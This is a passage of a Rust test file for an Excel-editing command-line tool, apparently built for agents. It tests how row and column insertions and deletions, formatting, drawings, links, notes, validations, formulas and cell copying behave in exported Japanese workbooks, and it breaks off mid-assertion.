/// lines, beside one they draw none, and fills run on.
#[test]
fn inserted_columns_draw_only_the_lines_both_sides_share() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:C1", "見出し", HEAD);
    for row in 3..=5 {
        for column in ["A", "B", "C"] {
            sheet.put(&format!("{column}{row}"), &format!("{column}{row}"), BODY);
        }
    }
    let (_temp, store) = project_bytes("block.xlsx", &workbook(vec![("表".into(), sheet)]), true);
    for after in ["C", "A"] {
        cli(
            &store,
            &[
                "columns",
                "insert",
                "block.xlsx",
                "--sheet",
                "表",
                "--after",
                after,
                "--reason",
                "列を追加",
            ],
            true,
        );
    }
    let candidate = export(&store, "block.xlsx", "block.xlsx");
    // Inside the table and the merge (B), the lines run on.
    assert_eq!(drawn(&candidate, "B3"), ("LRTB".into(), false));
    assert_eq!(drawn(&candidate, "B1"), ("LRTB".into(), true));
    // Beside them (E), no line sticks out; the header's fill runs on.
    assert_eq!(drawn(&candidate, "E3"), (String::new(), false));
    assert_eq!(drawn(&candidate, "E1"), (String::new(), true));
    assert_eq!(drawn(&candidate, "D3"), ("LRTB".into(), false));
}

/// A deletion taking whole the rows or columns of an object that moves and
/// sizes with its cells deletes it, as Excel does, and its text leaves the
/// content; taking the deletion back brings the text back. A placed object
/// is not deleted so, and a deleted one cannot be placed.
#[test]
fn deletions_take_the_drawings_they_hold() {
    let (_temp, store) = project_bytes("drawing.xlsx", &drawing_sheet(), true);
    let page = |store: &Store| {
        String::from_utf8(files(store, "drawing.xlsx")["content/構成.yml"].clone()).unwrap()
    };
    assert!(page(&store).contains("サーバ"));
    let deleted = cli(
        &store,
        &[
            "columns",
            "delete",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--from",
            "F",
            "--count",
            "3",
            "--id",
            "cols",
            "--reason",
            "列を削除",
        ],
        true,
    );
    assert_eq!(deleted["check"]["state"], "needs_review", "{deleted}");
    // The reply names the drawing the columns take with them, with the cells
    // it covered, and how to keep one; the group right of them moves left.
    let changes = &deleted["drawings"];
    assert_eq!(
        changes["deleted"].as_array().map(Vec::len),
        Some(1),
        "{deleted}"
    );
    assert_eq!(
        changes["deleted"][0]["id"], "xl/drawings/drawing1.xml#6",
        "{deleted}"
    );
    assert_eq!(changes["deleted"][0]["text"], "サーバ", "{deleted}");
    assert_eq!(changes["deleted"][0]["cells"], "F2:H5", "{deleted}");
    let group = |list: &Value| {
        list.as_array()
            .into_iter()
            .flatten()
            .find(|drawing| drawing["id"] == "xl/drawings/drawing1.xml#8")
            .cloned()
            .unwrap_or_default()
    };
    assert_eq!(
        group(&changes["moved"])["cells"],
        json!({"before":"J2:L5","after":"G2:I5"}),
        "{deleted}"
    );
    let warning = deleted["warnings"][0].as_str().unwrap_or_default();
    assert!(
        warning.contains("xl/drawings/drawing1.xml#6")
            && warning.contains("--placement oneCell")
            && warning.contains("documents operations remove drawing.xlsx cols"),
        "{deleted}"
    );
    assert!(!page(&store).contains("サーバ"), "{}", page(&store));
    let refused = cli(
        &store,
        &[
            "drawings",
            "place",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--drawing",
            "xl/drawings/drawing1.xml#6",
            "--placement",
            "oneCell",
            "--reason",
            "配置",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "target_not_found", "{refused}");
    let candidate = export(&store, "drawing.xlsx", "drawing.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(!drawing.contains(r#"cNvPr id="6""#), "{drawing}");
    // The connector reaching into the columns, and the rest, stay.
    for id in ["2", "7", "8", "9"] {
        assert!(
            drawing.contains(&format!(r#"cNvPr id="{id}""#)),
            "{id}: {drawing}"
        );
    }
    cli(
        &store,
        &["operations", "remove", "drawing.xlsx", "--id", "cols"],
        true,
    );
    assert!(page(&store).contains("サーバ"));
    // Rows inserted inside the drawings make them taller.
    let inserted = cli(
        &store,
        &[
            "rows",
            "insert",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--after",
            "3",
            "--reason",
            "行を追加",
            "--dry-run",
        ],
        true,
    );
    let resized = &inserted["drawings"]["resized"];
    assert!(
        resized
            .as_array()
            .into_iter()
            .flatten()
            .any(|drawing| drawing["id"] == "xl/drawings/drawing1.xml#2"
                && drawing["cells"] == json!({"before":"B2:D5","after":"B2:D6"})),
        "{inserted}"
    );
    assert!(inserted["drawings"].get("deleted").is_none(), "{inserted}");
    // A group placed out of the rows a later deletion takes stays, moved
    // up with the rows below them; the group itself is placed, with what
    // it holds.
    cli(
        &store,
        &[
            "drawings",
            "place",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--drawing",
            "xl/drawings/drawing1.xml#8",
            "--from",
            "B10",
            "--to",
            "D12",
            "--placement",
            "twoCell",
            "--reason",
            "配置",
        ],
        true,
    );
    let deleted = cli(
        &store,
        &[
            "rows",
            "delete",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--from",
            "2",
            "--count",
            "4",
            "--reason",
            "行を削除",
        ],
        true,
    );
    assert_eq!(deleted["state"], "written", "{deleted}");
    assert_eq!(
        group(&deleted["drawings"]["moved"])["cells"],
        json!({"before":"B10:C11","after":"B6:C7"}),
        "{deleted}"
    );
    assert!(page(&store).contains("内側"), "{}", page(&store));
    let candidate = export(&store, "drawing.xlsx", "placed.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(
        drawing.contains(r#"<xdr:twoCellAnchor><xdr:from><xdr:col>1</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>5</xdr:row>"#)
            && drawing.contains("内側"),
        "{drawing}"
    );
    // A drawing placed into rows a later deletion takes goes with them.
    cli(
        &store,
        &[
            "drawings",
            "place",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--drawing",
            "xl/drawings/drawing1.xml#8",
            "--from",
            "B15",
            "--to",
            "D16",
            "--reason",
            "配置",
        ],
        true,
    );
    let taken = cli(
        &store,
        &[
            "rows",
            "delete",
            "drawing.xlsx",
            "--sheet",
            "構成",
            "--from",
            "14",
            "--count",
            "3",
            "--reason",
            "行を削除",
        ],
        true,
    );
    assert_eq!(
        group(&taken["drawings"]["deleted"])["name"],
        "Group 8",
        "{taken}"
    );
    assert!(!page(&store).contains("内側"), "{}", page(&store));
    let candidate = export(&store, "drawing.xlsx", "taken.xlsx");
    let drawing = part_text(&candidate, "xl/drawings/drawing1.xml");
    assert!(!drawing.contains("内側"), "{drawing}");
}

/// A format given before rows are inserted reaches the rows formatted like
/// the cells it formats, their height included, as Excel copies the format a
/// row has when rows are inserted after it.
#[test]
fn formats_reach_rows_inserted_after_the_cells_they_format() {
    let (_temp, store) = project_bytes("layout.xlsx", &layout_book(), true);
    cli(
        &store,
        &[
            "format",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--range",
            "A3:C3",
            "--wrap",
            "true",
            "--row-height",
            "40",
            "--reason",
            "折り返す",
        ],
        true,
    );
    cli(
        &store,
        &[
            "rows",
            "insert",
            "layout.xlsx",
            "--sheet",
            "概要",
            "--after",
            "3",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "layout.xlsx", "layout.xlsx");
    let sheet = part_text(&candidate, "xl/worksheets/sheet1.xml");
    let styles = part_text(&candidate, "xl/styles.xml");
    let sheet = roxmltree::Document::parse(&sheet).unwrap();
    let styles = roxmltree::Document::parse(&styles).unwrap();
    let xfs: Vec<_> = styles
        .descendants()
        .find(|n| n.tag_name().name() == "cellXfs")
        .unwrap()
        .children()
        .filter(roxmltree::Node::is_element)
        .collect();
    for row in ["3", "4"] {
        let node = sheet
            .descendants()
            .find(|n| n.tag_name().name() == "row" && n.attribute("r") == Some(row))
            .unwrap();
        assert_eq!(node.attribute("ht"), Some("40"), "row {row}");
        let cell = node
            .children()
            .find(|n| n.attribute("r") == Some(&*format!("C{row}")))
            .unwrap();
        let xf = xfs[cell.attribute("s").unwrap().parse::<usize>().unwrap()];
        assert!(
            xf.children().any(
                |n| n.tag_name().name() == "alignment" && n.attribute("wrapText") == Some("1")
            ),
            "row {row}"
        );
    }
}

/// The CLI tells what an agent needs to place rows right: the values from
/// the left of the rows around an insertion, the merges of its style rows
/// it makes again unless told not to, and, for a value edit naming a cell by
/// the address pending operations show, where that cell of the original is.
/// Columns go in beside a merge past the last value too.
#[test]
fn edits_tell_where_cells_and_merges_go() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    for (column, head) in [
        ("A", "番号"),
        ("B", "名称"),
        ("AA", "区分"),
        ("AB", "値"),
        ("AC", "備考"),
    ] {
        sheet.put(&format!("{column}1"), head, HEAD);
    }
    for row in 2..=3 {
        sheet.put(&format!("A{row}"), &row.to_string(), BODY);
        sheet.merge(&format!("B{row}:Z{row}"), &format!("名称{row}"), BODY);
        for column in ["AA", "AB"] {
            sheet.put(&format!("{column}{row}"), &format!("{column}{row}"), BODY);
        }
        sheet.merge(&format!("AC{row}:AF{row}"), &format!("備考{row}"), BODY);
    }
    let (_temp, store) = project_bytes("wide.xlsx", &workbook(vec![("一覧".into(), sheet)]), true);
    let insert = |extra: &[&str]| {
        let mut args = vec![
            "rows",
            "insert",
            "wide.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "2",
            "--reason",
            "行を追加",
            "--dry-run",
        ];
        args.extend(extra);
        cli(&store, &args, true)
    };
    let plain = insert(&[]);
    let above = plain["neighbors"]["above"]["values"].as_object().unwrap();
    // A, B, AA and AB, not A, AA, AB and AC in the order of their names.
    assert!(
        above.contains_key("B") && !above.contains_key("AC"),
        "{plain}"
    );
    assert_eq!(plain["operation"]["merges"], true, "{plain}");
    let left = insert(&["--no-merges"]);
    assert!(left["operation"].get("merges").is_none(), "{left}");
    // Inside the merged remarks AC:AF, past the last column holding a value.
    cli(
        &store,
        &[
            "columns",
            "insert",
            "wide.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "AD",
            "--reason",
            "備考を広げる",
        ],
        true,
    );
    let past = cli(
        &store,
        &[
            "columns",
            "insert",
            "wide.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "AH",
            "--reason",
            "列を追加",
        ],
        false,
    );
    assert_eq!(past["error"]["code"], "invalid_position", "{past}");
    cli(
        &store,
        &[
            "rows",
            "insert",
            "wide.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "1",
            "--reason",
            "行を追加",
        ],
        true,
    );
    // A3 shows the original A2 now, and A2 the inserted row: the address
    // read before the insertion is refused and told where its cell is.
    let refused = values(
        &store,
        "wide.xlsx",
        false,
        json!([{"sheet":"一覧","cell":"A2","before":2,"after":5}]),
        false,
    );
    assert_eq!(refused["error"]["code"], "before_mismatch", "{refused}");
    assert_eq!(refused["error"]["target"]["cell"], "A2", "{refused}");
    assert_eq!(refused["error"]["moved"]["shown_at"], "A3", "{refused}");
    let written = values(
        &store,
        "wide.xlsx",
        false,
        json!([{"sheet":"一覧","cell":"A3","before":2,"after":5}]),
        true,
    );
    assert_eq!(
        written["written"]["edits"][0]["target"],
        json!({"sheet":"一覧","cell":"A3"}),
        "{written}"
    );
}

/// A bordered table of three columns under a header row, rows 1 to 4.
fn grid_book() -> Vec<u8> {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    for (column, head) in [("A", "番号"), ("B", "名称"), ("C", "金額")] {
        sheet.put(&format!("{column}1"), head, HEAD);
    }
    for row in 2..=4 {
        sheet.put(&format!("A{row}"), &row.to_string(), BODY);
        sheet.put(&format!("B{row}"), &format!("品目{row}"), BODY);
        sheet.put(&format!("C{row}"), &format!("{}", row * 1000), BODY);
    }
    workbook(vec![("一覧".into(), sheet)])
}

/// `documents format` sets font emphasis, fills, number formats and lines
/// on edges of the range; a line of the range's edge belongs to its cells,
/// as Excel keeps it, so the cell facing it across the edge loses its own.
#[test]
fn formats_set_emphasis_fills_number_formats_and_lines() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    cli(
        &store,
        &[
            "format",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--range",
            "A2:C4",
            "--bold",
            "true",
            "--fill",
            "ffeb9c",
            "--number-format",
            "#,##0",
            "--border",
            "outline:medium",
            "--border",
            "inside:none",
            "--reason",
            "強調する",
        ],
        true,
    );
    let refused = cli(
        &store,
        &[
            "format",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--range",
            "A2",
            "--border",
            "around:thin",
            "--reason",
            "線",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_format", "{refused}");
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    // The corner draws the outline only; inside, the lines are gone.
    assert_eq!(drawn(&candidate, "A2"), ("LT".into(), true));
    assert_eq!(drawn(&candidate, "B3"), (String::new(), true));
    assert_eq!(drawn(&candidate, "C4"), ("RB".into(), true));
    // The header keeps its sides but the one facing the range.
    assert_eq!(drawn(&candidate, "A1").0, "LRT");
    let styles = part_text(&candidate, "xl/styles.xml");
    // #,##0 is the built-in number format 3.
    assert!(styles.contains(r#"numFmtId="3""#), "{styles}");
    assert!(
        styles.contains(r#"rgb="FFFFEB9C""#) && styles.contains("<b/>"),
        "{styles}"
    );
    assert!(styles.contains(r#"style="medium""#), "{styles}");
}

/// The style of the line drawn on the `side` of the cell `address` of the
/// first sheet of the workbook at `path`, as its format writes it.
fn side_style(path: &Path, address: &str, side: &str) -> Option<String> {
    let sheet = part_text(path, "xl/worksheets/sheet1.xml");
    let styles = part_text(path, "xl/styles.xml");
    let sheet = roxmltree::Document::parse(&sheet).unwrap();
    let styles = roxmltree::Document::parse(&styles).unwrap();
    let style: usize = sheet
        .descendants()
        .find(|n| n.tag_name().name() == "c" && n.attribute("r") == Some(address))
        .and_then(|c| c.attribute("s"))
        .unwrap_or("0")
        .parse()
        .unwrap();
    let list = |name: &str| -> Vec<roxmltree::Node<'_, '_>> {
        styles
            .descendants()
            .find(|n| n.tag_name().name() == name)
            .unwrap()
            .children()
            .filter(roxmltree::Node::is_element)
            .collect()
    };
    let border: usize = list("cellXfs")[style]
        .attribute("borderId")
        .unwrap_or("0")
        .parse()
        .unwrap();
    list("borders")[border]
        .children()
        .find(|n| n.tag_name().name() == side)
        .and_then(|n| n.attribute("style"))
        .map(str::to_owned)
}

/// The line drawn under the cell at `column` and `row`: the heavier of its
/// bottom and the top of the cell below, as Excel shows the two.
fn line_under(path: &Path, column: &str, row: u32) -> String {
    let weight = |line: &Option<String>| match line.as_deref() {
        Some("thin") => 1,
        Some("medium") => 2,
        Some(_) => 3,
        None => 0,
    };
    let bottom = side_style(path, &format!("{column}{row}"), "bottom");
    let top = side_style(path, &format!("{column}{}", row + 1), "top");
    let line = if weight(&top) > weight(&bottom) {
        top
    } else {
        bottom
    };
    line.unwrap_or_default()
}

/// Rows inserted right after a table's last record take its format, but the
/// table's heavier bottom line goes under the new last row only, and the
/// former last record draws the line between records; a row inserted
/// inside the table leaves the lines as Excel's Insert does.
#[test]
fn rows_added_after_the_last_record_move_the_table_bottom_edge() {
    let (_outlined_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    cli(
        &store,
        &[
            "format",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--range",
            "A4:C4",
            "--border",
            "bottom:medium",
            "--reason",
            "表の下端",
        ],
        true,
    );
    let outlined = fs::read(export(&store, "grid.xlsx", "grid.xlsx")).unwrap();
    let (_temp, store) = project_bytes("grid.xlsx", &outlined, true);
    for (after, count) in [("4", "2"), ("2", "1")] {
        cli(
            &store,
            &[
                "rows",
                "insert",
                "grid.xlsx",
                "--sheet",
                "一覧",
                "--after",
                after,
                "--count",
                count,
                "--reason",
                "行を追加",
            ],
            true,
        );
    }
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    // Row 3 is inserted inside; rows 6 and 7 follow the former last record.
    for column in ["A", "B", "C"] {
        let lines: Vec<String> = (2..=7)
            .map(|row| line_under(&candidate, column, row))
            .collect();
        assert_eq!(
            lines,
            ["thin", "thin", "thin", "thin", "thin", "medium"],
            "{column}"
        );
    }
    // A row added after the last record in the format of another record
    // leaves the bottom line above it, which export names for apply to wait
    // on; the last record's format, as above, does not.
    let (_styled_temp, store) = project_bytes("grid.xlsx", &outlined, true);
    let exported = |name: &str| {
        cli(
            &store,
            &[
                "export",
                "grid.xlsx",
                "--reviewer",
                "fixture",
                "--out",
                name,
                "--no-render",
            ],
            true,
        )
    };
    let add = |style: &str| {
        cli(
            &store,
            &[
                "rows",
                "insert",
                "grid.xlsx",
                "--sheet",
                "一覧",
                "--after",
                "4",
                "--style-from",
                style,
                "--id",
                "added",
                "--reason",
                "行を追加",
            ],
            true,
        )
    };
    add("3");
    let left = exported("left.xlsx");
    assert_eq!(
        left["form_differences"],
        json!([{"kind":"bottom_line_above_inserted_rows","sheet":"一覧","rows":"5:5","line_under_row":4,"columns":"A:C"}]),
        "{left}"
    );
    assert!(
        left["detail"]
            .as_str()
            .is_some_and(|detail| detail.contains("--style-from line_under_row")),
        "{left}"
    );
    cli(
        &store,
        &["operations", "remove", "grid.xlsx", "added"],
        true,
    );
    add("4");
    let moved = exported("moved.xlsx");
    assert!(moved.get("form_differences").is_none(), "{moved}");
}

/// Text written into a cell empty in the original keeps that cell's font;
/// where the values of its column around it agree on another, as the marks
/// beside a table do, export names it for apply to wait on, until the cell
/// takes their look.
#[test]
fn text_written_into_an_empty_cell_unlike_its_column_is_named_on_export() {
    use crate::support::hard_cases::{BODY, MARK, Sheet, workbook};
    let mut sheet = Sheet::default();
    for row in 1..=6 {
        sheet.put(&format!("B{row}"), &format!("項目{row}"), BODY);
    }
    sheet.put("A3", "△1.1", MARK);
    sheet.put("A5", "△1.2", MARK);
    // An input cell of a form between two labels, formatted for its value.
    sheet.put("D3", "氏名", MARK);
    sheet.put("D4", "", BODY);
    sheet.put("D5", "住所", MARK);
    let (_temp, store) = project_bytes("marks.xlsx", &workbook(vec![("項目".into(), sheet)]), true);
    values(
        &store,
        "marks.xlsx",
        false,
        json!([
            {"sheet":"項目","cell":"A4","before":null,"after":"△1.3"},
            {"sheet":"項目","cell":"B7","before":null,"after":"項目7"},
            {"sheet":"項目","cell":"D4","before":null,"after":"山田"},
        ]),
        true,
    );
    let exported = |name: &str| {
        cli(
            &store,
            &[
                "export",
                "marks.xlsx",
                "--reviewer",
                "fixture",
                "--out",
                name,
                "--no-render",
            ],
            true,
        )
    };
    // The mark is in the font of the empty cell; the item below the others
    // is in theirs, and the input cell has a format of its own.
    let unlike = exported("unlike.xlsx");
    let differences = &unlike["form_differences"];
    assert_eq!(differences.as_array().map(Vec::len), Some(1), "{unlike}");
    assert_eq!(differences[0]["kind"], "font_unlike_column", "{unlike}");
    assert_eq!(differences[0]["cell"], "A4", "{unlike}");
    assert_eq!(differences[0]["like_cell"], "A3", "{unlike}");
    assert!(
        unlike["detail"]
            .as_str()
            .is_some_and(|detail| detail.contains("--range <cell> --from <like_cell>")),
        "{unlike}"
    );
    cli(
        &store,
        &[
            "format",
            "marks.xlsx",
            "--sheet",
            "項目",
            "--range",
            "A4",
            "--from",
            "A3",
            "--reason",
            "改版マークの書式",
        ],
        true,
    );
    let like = exported("like.xlsx");
    assert!(like.get("form_differences").is_none(), "{like}");
}

/// A table striped by fills keeps its stripes alternating over the rows
/// inserted into it and deleted from it: the rows below a change take the
/// other fill where Excel would leave two rows of one fill together.
#[test]
fn stripes_keep_alternating_over_inserted_and_deleted_rows() {
    use crate::support::hard_cases::{BODY, FILLED, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    for (column, head) in [("A", "番号"), ("B", "名称"), ("C", "金額")] {
        sheet.put(&format!("{column}1"), head, HEAD);
    }
    for row in 2..=7 {
        let look = if row % 2 == 0 { BODY } else { FILLED };
        sheet.put(&format!("A{row}"), &row.to_string(), look);
        sheet.put(&format!("B{row}"), &format!("品目{row}"), look);
        sheet.put(&format!("C{row}"), &format!("{}", row * 100), look);
    }
    let book = workbook(vec![("一覧".into(), sheet)]);
    let filled = |path: &Path, last: u32| -> Vec<bool> {
        (2..=last)
            .map(|row| drawn(path, &format!("B{row}")).1)
            .collect()
    };
    let striped = |last: u32| -> Vec<bool> { (2..=last).map(|row| row % 2 == 1).collect() };
    let edit = |args: &[&str]| -> (tempfile::TempDir, std::path::PathBuf) {
        let (temp, store) = project_bytes("list.xlsx", &book, true);
        let mut command = vec![args[0], args[1], "list.xlsx", "--sheet", "一覧"];
        command.extend(&args[2..]);
        command.extend(["--reason", "行を変える"]);
        cli(&store, &command, true);
        (temp, export(&store, "list.xlsx", "list.xlsx"))
    };
    // One row after row 4, a row of no fill: it takes the fill, and so on down.
    let (_inserted_temp, inserted) = edit(&["rows", "insert", "--after", "4"]);
    assert_eq!(filled(&inserted, 8), striped(8));
    // Row 3 deleted: rows 4 to 7 move up and take the other fills.
    let (_deleted_temp, deleted) = edit(&["rows", "delete", "--from", "3"]);
    assert_eq!(filled(&deleted, 6), striped(6));
    // The heading keeps its own fill.
    assert!(drawn(&inserted, "B1").1);
}

/// Links, notes, data validations and conditional formats are set on and
/// cleared from ranges named as the operations before leave them; the
/// operations after move them with the cells, rules growing into rows
/// inserted inside them, as Excel does. The extraction reads them back.
#[test]
fn links_notes_validations_and_conditional_formats_follow_the_cells() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    crate::support::configure(&store.root, "external_references", json!("allow"));
    let run = |args: &[&str]| {
        let mut all = vec![
            args[0],
            args[1],
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--reason",
            "設定",
        ];
        all.extend(&args[2..]);
        cli(&store, &all, true)
    };
    run(&[
        "links",
        "set",
        "--range",
        "B2",
        "--url",
        "https://example.com/item",
    ]);
    run(&[
        "links",
        "set",
        "--range",
        "B3",
        "--location",
        "一覧!A1",
        "--tooltip",
        "先頭へ",
    ]);
    run(&["notes", "set", "--cell", "C2", "--text", "税抜の金額"]);
    run(&["notes", "set", "--cell", "C3", "--text", "消す"]);
    run(&["notes", "clear", "--range", "C3"]);
    run(&[
        "validations",
        "set",
        "--range",
        "A2:A4",
        "--type",
        "whole",
        "--operator",
        "between",
        "--value1",
        "1",
        "--value2",
        "99",
    ]);
    run(&[
        "validations",
        "set",
        "--range",
        "B2:B4",
        "--list",
        "品目2,品目3,品目4",
    ]);
    run(&["validations", "clear", "--range", "B4"]);
    run(&[
        "conditional-formats",
        "add",
        "--range",
        "A2:C4",
        "--formula",
        "=$C2>2500",
        "--fill",
        "FFC7CE",
        "--bold",
    ]);
    let refused = cli(
        &store,
        &[
            "conditional-formats",
            "add",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--range",
            "A2",
            "--formula",
            "=A2>1",
            "--reason",
            "書式なし",
        ],
        false,
    );
    assert_eq!(refused["error"]["code"], "invalid_rule", "{refused}");
    cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "2",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    let book = Workbook::open(&candidate).unwrap();
    let sheet = &book.sheets[0];
    assert_eq!(
        sheet["links"],
        json!([{"range":"B2","url":"https://example.com/item"},
            {"range":"B4","location":"一覧!A1","tooltip":"先頭へ"}]),
        "{sheet}"
    );
    let notes: Vec<_> = sheet["comments"]
        .as_array()
        .unwrap()
        .iter()
        .map(|note| (note["address"].clone(), note["text"].clone()))
        .collect();
    assert_eq!(notes, vec![(json!("C2"), json!("税抜の金額"))]);
    let validations: Vec<_> = sheet["validations"]
        .as_array()
        .unwrap()
        .iter()
        .map(|rule| (rule["range"].clone(), rule["type"].clone()))
        .collect();
    assert_eq!(
        validations,
        vec![
            (json!("A2:A5"), json!("whole")),
            (json!("B2:B4"), json!("list"))
        ]
    );
    assert_eq!(
        sheet["conditional_formats"],
        json!([{"range":"A2:C5","rules":[{"type":"expression","priority":1,
            "formulas":["$C2>2500"],"format":{"bold":true,"fill":"FFC7CE"}}]}])
    );
    // The linked cell looks like a link.
    let styles = part_text(&candidate, "xl/styles.xml");
    assert!(styles.contains(r#"<color theme="10"/>"#), "{styles}");
    // Cleared, they are gone; the values stay.
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    crate::support::configure(&store.root, "external_references", json!("allow"));
    let run = |args: &[&str]| {
        let mut all = vec![
            args[0],
            args[1],
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--reason",
            "設定",
        ];
        all.extend(&args[2..]);
        cli(&store, &all, true)
    };
    run(&[
        "links",
        "set",
        "--range",
        "A2:C2",
        "--url",
        "https://example.com",
    ]);
    run(&["links", "clear", "--range", "B2"]);
    let candidate = export(&store, "grid.xlsx", "cleared.xlsx");
    let book = Workbook::open(&candidate).unwrap();
    assert_eq!(book.sheets[0]["links"], json!([]));
    assert_eq!(cells(fs::read(&candidate).unwrap(), "一覧")["B2"], "品目2");
}

/// The formula of the cell `address` of the first sheet of the workbook at
/// `path`, if it holds one.
fn formula_at(path: &Path, address: &str) -> Option<String> {
    let book = Workbook::open(path).unwrap();
    book.cells[0]
        .iter()
        .find(|cell| &*cell.address == address)
        .and_then(|cell| cell.formula.as_deref().map(str::to_owned))
}

/// Formulas go into cells the original leaves empty and into cells rows
/// inserted add, given as `{formula: =...}` values of the insertion or as
/// value edits with `formula`; written in the original's places, they move
/// with the operations as Excel moves them, and leave with the rows taken
/// back. A formula is not given to a cell holding a value.
#[test]
fn formulas_go_into_empty_and_inserted_cells() {
    let (_temp, store) = project_bytes("grid.xlsx", &grid_book(), true);
    fs::write(
        store.root.join("rows.yml"),
        "- {A: {formula: \"=ROW()-1\"}, B: 品目X, C: {formula: \"=C4*2\"}}\n",
    )
    .unwrap();
    cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "4",
            "--values",
            "rows.yml",
            "--id",
            "ins",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let page = String::from_utf8(files(&store, "grid.xlsx")["content/一覧.yml"].clone()).unwrap();
    assert!(
        page.contains("番号: =ROW()-1") && page.contains("金額: =C4*2"),
        "{page}"
    );
    let written = values(
        &store,
        "grid.xlsx",
        false,
        json!([{"sheet":"一覧","cell":"D2","before":null,"after":"=C2+C3","formula":true}]),
        true,
    );
    assert_eq!(written["state"], "written", "{written}");
    let refused = values(
        &store,
        "grid.xlsx",
        false,
        json!([{"sheet":"一覧","cell":"C2","before":2000,"after":"=1+1","formula":true}]),
        false,
    );
    assert_eq!(refused["error"]["code"], "not_editable", "{refused}");
    cli(
        &store,
        &[
            "rows",
            "insert",
            "grid.xlsx",
            "--sheet",
            "一覧",
            "--after",
            "1",
            "--reason",
            "行を追加",
        ],
        true,
    );
    let candidate = export(&store, "grid.xlsx", "grid.xlsx");
    // Row 5 inserted after row 4 is row 6 below the row inserted after 1.
    assert_eq!(formula_at(&candidate, "A6").as_deref(), Some("ROW()-1"));
    assert_eq!(formula_at(&candidate, "C6").as_deref(), Some("C5*2"));
    assert_eq!(formula_at(&candidate, "D3").as_deref(), Some("C3+C4"));
    assert_eq!(cells(fs::read(&candidate).unwrap(), "一覧")["B6"], "品目X");
    // Cleared and taken back, the cells are empty again.
    values(
        &store,
        "grid.xlsx",
        false,
        // The cell is named where it is shown now, under the row inserted
        // after 1; its formula is held as it was written.
        json!([{"sheet":"一覧","cell":"D3","before":"=C2+C3","after":null}]),
        true,
    );
    let operations = cli(&store, &["operations", "list", "grid.xlsx"], true);
    let last = operations["items"][1]["id"].as_str().unwrap().to_owned();
    cli(
        &store,
        &["operations", "remove", "grid.xlsx", "--id", &last],
        true,
    );
    cli(
        &store,
        &["operations", "remove", "grid.xlsx", "--id", "ins"],
        true,
    );
    let page = String::from_utf8(files(&store, "grid.xlsx")["content/一覧.yml"].clone()).unwrap();
    assert!(
        !page.contains("=ROW()-1") && !page.contains("=C2+C3"),
        "{page}"
    );
}

/// `documents cells copy` pastes a range as Excel does: its values, its
/// formulas with their relative references moved by the distance pasted,
/// its formats and merges, and its links, notes, validations and
/// conditional formats; a formula is not pasted over a value.
#[test]
fn copied_cells_paste_values_formulas_formats_and_merges() {
    use crate::support::hard_cases::{BODY, HEAD, Sheet, workbook};
    let mut sheet = Sheet::default();
    sheet.merge("A1:B1", "見出し", HEAD);
    sheet.put("A2", "品目", BODY);
    sheet.put("B2", "10", BODY);
    sheet.put("A4", "既存", BODY);
    let (_temp, store) = project_bytes("copy.xlsx", &workbook(vec![("表".into(), sheet)]), true);
    values(
        &store,
        "copy.xlsx",
        false,
        json!([{"sheet":"表","cell":"C2","before":null,"after":"=B2*2","formula":true}]),
        true,
    );
    cli(
        &store,
        &[
            "notes",
            "set",
            "copy.xlsx",
            "--sheet",
            "表",
            "--cell",
            "A2",
            "--text",
            "注記",
            "--reason",
            "注記",
        ],
        true,
    );
    let copied = cli(
        &store,
        &[
            "cells",
            "copy",
            "copy.xlsx",
            "--sheet",
            "表",
            "--range",
            "A1:C2",
            "--to",
            "A6",
            "--id",
            "cp",
            "--reason",
            "写す",
        ],
        true,
    );
    assert_eq!(copied["state"], "written", "{copied}");
    // A range of the copied cells' size is pasted from its top left cell, as
    // Excel pastes to a selection; one of another size names that cell.
    let to = |place: &str, expected: bool| {
        cli(
            &store,
            &[
                "cells",
                "copy",
                "copy.xlsx",
                "--sheet",
                "表",
                "--range",
                "A1:C2",
                "--to",
                place,
                "--reason",
                "写す",
                "--dry-run",
            ],
            expected,
        )
    };
    let pasted = to("E6:G7", true);
    assert_eq!(pasted["ok"], true, "{pasted}");
    let refused = to("E6:F7", false);
    assert_eq!(refused["error"]["code"], "invalid_range", "{refused}");
    assert!(
        refused["error"]["message"]
            .as_str()
